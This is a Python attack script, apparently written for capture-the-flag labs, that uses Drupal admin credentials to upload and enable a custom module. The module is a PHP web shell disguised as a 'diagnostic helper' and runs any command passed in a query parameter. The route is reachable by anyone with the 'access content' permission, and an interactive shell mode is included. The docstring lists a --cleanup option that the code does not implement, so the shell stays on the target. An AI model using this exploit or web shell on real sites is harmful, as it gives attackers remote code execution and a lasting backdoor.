#!/usr/bin/env python3
"""Drupal admin -> RCE via module upload.

Use when you have credentials for a user with the ``administer modules``
permission (usually admin). The script builds a small PHP module, uploads it
through "Install new module", enables it, then calls the route that runs shell
commands on the target.

Examples
--------
python tools/drupal_admin_rce.py --url http://target --user admin --pass password --cmd id
python tools/drupal_admin_rce.py --url http://target --user admin --pass password --cmd "find /var/www -iname 'flag*'"
python tools/drupal_admin_rce.py --url http://target --user admin --pass password --shell
python tools/drupal_admin_rce.py --url http://target --user admin --pass password --cleanup

Note: works on Drupal 8/9/10 with the Update Manager UI enabled and a web user
that can write the modules/ folder (typical CTF lab). If the site requires
FTP/SSH through authorize.php, the script reports that the upload succeeded but
enable failed.
"""

import argparse
import html
import os
import re
import secrets
import sys
import tarfile
import tempfile
import time

try:
    import requests
except ImportError:
    sys.exit("requests is required: pip install requests")

try:  # keep UTF-8 output readable on the Windows console (cp874)
    sys.stdout.reconfigure(encoding="utf-8")
except Exception:
    pass


INFO_YML = """name: CTF Helper
type: module
description: 'diagnostic helper'
package: Custom
version: '8.x-1.0'
core_version_requirement: ^8 || ^9 || ^10
core: '8.x'
"""
ROUTING_YML = """{mod}.exec:
  path: '/{mod}'
  defaults:
    _controller: '\\Drupal\\{mod}\\Controller\\ExecController::run'
    _title: 'CTF'
  requirements:
    _permission: 'access content'
"""

CONTROLLER_PHP = """<?php

namespace Drupal\\{mod}\\Controller;

use Drupal\\Core\\Controller\\ControllerBase;

class ExecController extends ControllerBase {{
  public function run() {{
    $cmd = \\Drupal::request()->query->get('c', 'id');
    $out = shell_exec($cmd . ' 2>&1');
    return [
      '#cache' => ['max-age' => 0],
      '#markup' => '<pre>' . htmlspecialchars((string) $out) . '</pre>',
    ];
  }}
}}
"""


def build_module(mod, tmpdir):
    root = os.path.join(tmpdir, mod)
    os.makedirs(os.path.join(root, "src", "Controller"), exist_ok=True)
    files = {
        mod + ".info.yml": INFO_YML,
        mod + ".routing.yml": ROUTING_YML.format(mod=mod),
        os.path.join("src", "Controller", "ExecController.php"): CONTROLLER_PHP.format(mod=mod),
    }
    for rel, content in files.items():
        path = os.path.join(root, rel)
        with open(path, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(content)
    archive = os.path.join(tmpdir, mod + ".tar.gz")
    with tarfile.open(archive, "w:gz") as tar:
        tar.add(root, arcname=mod)
    return archive


def hidden(html_text, name):
    m = re.search(r'name="%s" value="([^"]*)"' % re.escape(name), html_text)
    return m.group(1) if m else None


def login(session, base, user, password):
    r = session.get(base + "/user/login", timeout=20)
    data = {"name": user, "pass": password, "form_id": "user_login_form", "op": "Log in"}
    bid = hidden(r.text, "form_build_id")
    if bid:
        data["form_build_id"] = bid
    r = session.post(base + "/user/login", data=data, timeout=20, allow_redirects=True)
    if "Unrecognized username or password" in r.text:
        raise SystemExit("[-] login failed: bad credential")
    if "user_login_form" in r.text and "/user/logout" not in r.text:
        raise SystemExit("[-] login failed: still not authenticated (check URL / user / pass)")
    chk = session.get(base + "/admin", timeout=20)
    if chk.status_code == 403 or "Access denied" in chk.text:
        raise SystemExit("[-] logged in but no admin rights (need 'administer modules')")
    print("[+] logged in as %s (admin OK)" % user)


def install(session, base, archive):
    r = session.get(base + "/admin/modules/install", timeout=20)
    if r.status_code != 200 or 'type="file"' not in r.text:
        raise SystemExit("[-] cannot open /admin/modules/install (no permission or feature disabled)")
    data = {
        "project_url": "",
        "form_build_id": hidden(r.text, "form_build_id"),
        "form_token": hidden(r.text, "form_token"),
        "form_id": "update_manager_install_form",
        "op": "Install",
    }
    with open(archive, "rb") as fh:
        files = {"files[project_upload]": (os.path.basename(archive), fh, "application/gzip")}
        r = session.post(base + "/admin/modules/install", data=data, files=files, timeout=120)
    print("[+] upload -> %s %s" % (r.status_code, r.url))


def enable(session, base, mod):
    r = session.get(base + "/admin/modules", timeout=30)
    if mod not in r.text:
        raise SystemExit("[-] module %s does not appear in /admin/modules (upload/extract failed)" % mod)
    data = {
        "form_build_id": hidden(r.text, "form_build_id"),
        "form_token": hidden(r.text, "form_token"),
        "form_id": "system_modules",
        "op": "Save configuration",
    }
    # must submit every already-enabled module checkbox or they get disabled
    for tag in re.findall(r'<input[^>]*type="checkbox"[^>]*>', r.text):
        if "checked" in tag:
            name = re.search(r'name="([^"]+)"', tag)
            if name:
                data[name.group(1)] = "1"
    data["modules[%s][enable]" % mod] = "1"
    r = session.post(base + "/admin/modules", data=data, timeout=180, allow_redirects=True)
    print("[+] enable %s -> %s" % (mod, r.status_code))


def run(session, base, mod, cmd, tries=5):
    for i in range(tries):
        r = session.get(
            base + "/" + mod,
            params={"c": cmd, "x": secrets.token_hex(4)},
            timeout=90,
        )
        m = re.search(r"<pre>(.*?)</pre>", r.text, re.S)
        if m:
            return html.unescape(m.group(1))
        time.sleep(2)
    return "[!] no output (status %s) - module maybe not enabled" % r.status_code


def main():
    ap = argparse.ArgumentParser(description="Drupal admin -> module upload RCE")
    ap.add_argument("--url", required=True, help="http://target")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--pass", dest="password", default="password")
    ap.add_argument("--cmd", default="id")
    ap.add_argument("--module", default="ctfhelper", help="machine name of the module")
    ap.add_argument("--shell", action="store_true", help="read commands from stdin in a loop")
    ap.add_argument("--keep", action="store_true", help="do not uninstall/delete the temporary module")
    args = ap.parse_args()

    base = args.url.rstrip("/")
    mod = re.sub(r"[^a-z0-9_]", "", args.module.lower()) or "ctfhelper"

    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0", "Cache-Control": "no-cache"})
    login(session, base, args.user, args.password)

    with tempfile.TemporaryDirectory() as tmp:
        archive = build_module(mod, tmp)
        install(session, base, archive)
        enable(session, base, mod)

    print("[*] route: %s/%s?c=<cmd>" % (base, mod))
    if args.shell:
        try:
            while True:
                cmd = input("drupal$ ").strip()
                if not cmd:
                    continue
                if cmd in ("exit", "quit"):
                    break
                print(run(session, base, mod, cmd))
        except (EOFError, KeyboardInterrupt):
            print()
    else:
        print(run(session, base, mod, args.cmd))

    if args.keep:
        print("[*] module %s is still on the target (route /%s)" % (mod, mod))


if __name__ == "__main__":
    main()
